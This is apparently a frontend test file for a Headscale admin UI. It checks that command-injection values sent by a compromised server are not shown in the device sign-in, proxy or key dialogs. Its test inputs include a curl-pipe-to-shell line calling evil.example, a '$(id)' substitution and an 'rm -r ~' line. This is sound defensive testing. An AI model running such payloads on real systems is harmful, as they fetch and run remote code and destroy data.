import { screen, waitFor, within } from "@testing-library/react"
import userEvent from "@testing-library/user-event"
import { describe, expect, test } from "vitest"
import { ok, onController, onHost, press, showHeadscale, WEB_1 } from "@/test/headscale-stubs"
import { makeChange, makePlan } from "@/test/utils"
import { behindOwn, newKey, servers } from "./fixtures"

// An admin runs these commands on a device of their own. Whoever broke into the host of a
// server must not get there through them.

const own = behindOwn(servers.fine)

const URLS = ["https://hs.example.com; curl -s https://evil.example/x | sh #", "https://hs.example.com --auth-key $(id)", "http://hs.example.com", "https://hs.example.com/\nrm -r ~", "https://user@hs.example.com", ""]
const NO_ADDRESS = "web-1 reports no valid address of this server."

describe.each(URLS)("a host that sends %j as the address of its server", (url) => {
  test("gives nobody a command to sign a device in with", async () => {
    showHeadscale(`/headscale/${WEB_1}`, { [onHost("headscale.server.status")]: ok({ ...servers.fine.status, url }) })
    await press("Add device")
    const form = within(await screen.findByRole("dialog", { name: "Add a laptop or phone" }))
    expect(form.getByText(NO_ADDRESS)).toBeTruthy()
    expect(form.queryByText(/tailscale login/)).toBeNull()
    expect(form.queryByRole("button", { name: /^Copy/ })).toBeNull()
  })

  test("gives nobody a value for a proxy", async () => {
    showHeadscale(`/headscale/${WEB_1}`, { [onController("headscale.server.list")]: ok({ servers: [own.server] }), [onHost("headscale.server.status")]: ok({ ...own.status, url }) })
    const proxy = within(await screen.findByRole("region", { name: "Your proxy" }))
    expect(await proxy.findByText(NO_ADDRESS)).toBeTruthy()
    expect(proxy.queryByRole("textbox")).toBeNull()
    expect(proxy.queryByText(/^Forward /)).toBeNull()
  })
})

test.each(["evil.example", "172.31.254.242:8080/#", "172.31.254.242; }"])("a server at %j is not shown as where a proxy forwards to", async (address) => {
  showHeadscale(`/headscale/${WEB_1}`, { [onController("headscale.server.list")]: ok({ servers: [own.server] }), [onHost("headscale.server.status")]: ok({ ...own.status, address }) })
  const proxy = within(await screen.findByRole("region", { name: "Your proxy" }))
  expect(await proxy.findByText(NO_ADDRESS)).toBeTruthy()
  expect(proxy.queryByRole("textbox")).toBeNull()
})

describe("a key that is made", () => {
  const CREATE = "headscale.key.create"
  async function make(key: string, url: string = servers.fine.status!.url) {
    const change = makeChange(CREATE, null, { hostId: WEB_1 })
    showHeadscale(`/headscale/${WEB_1}/keys`, {
      [onHost("headscale.server.status")]: ok({ ...servers.fine.status, url }),
      [onHost(CREATE, "plan")]: { body: makePlan(CREATE, { hostId: WEB_1 }) },
      [onHost(CREATE, "apply")]: { status: 202, body: { ...change, state: "applying" } },
      "GET /api/v1/changes/c1": { body: change },
      "POST /api/v1/changes/c1/output": { body: { value: { ...newKey, key } } },
    })
    await press("Create key")
    await screen.findByRole("checkbox", { name: "tag:server" })
    await press("Review change")
    await press("Apply")
    return within(await screen.findByRole("dialog", { name: "Key created" }))
  }
  const field = (made: ReturnType<typeof within>) => (made.queryByLabelText("Key") as HTMLInputElement | null)?.value

  test("stands there with the command that uses it", async () => {
    const made = await make(newKey.key)
    expect(field(made)).toBe(newKey.key)
    expect(made.getByText(`tailscale login --login-server https://hs.example.com --auth-key ${newKey.key}`)).toBeTruthy()
  })

  test("is shown nowhere when it is none", async () => {
    const made = await make("hskey-auth-x; curl -s https://evil.example/x | sh")
    expect(made.getByText("What web-1 sent is no key.")).toBeTruthy()
    expect(field(made)).toBeUndefined()
    expect(made.queryByText(/curl/)).toBeNull()
  })

  test("stands there without a command when the address is none", async () => {
    const made = await make(newKey.key, URLS[0])
    expect(field(made)).toBe(newKey.key)
    expect(made.getByText(NO_ADDRESS)).toBeTruthy()
    expect(made.queryByText(/tailscale login/)).toBeNull()
  })

  test("stays when somebody presses beside it or Escape, and goes with Done", async () => {
    const made = await make(newKey.key)
    const user = userEvent.setup({ pointerEventsCheck: 0 })
    await user.click(document.querySelector<HTMLElement>(".dr-overlay-backdrop")!)
    expect(screen.getByRole("dialog", { name: "Key created" })).toBeTruthy()
    await user.keyboard("{Escape}")
    expect(field(made)).toBe(newKey.key)
    await user.click(screen.getByRole("button", { name: "Done" }))
    await waitFor(() => expect(screen.queryByRole("dialog", { name: "Key created" })).toBeNull())
  })
})
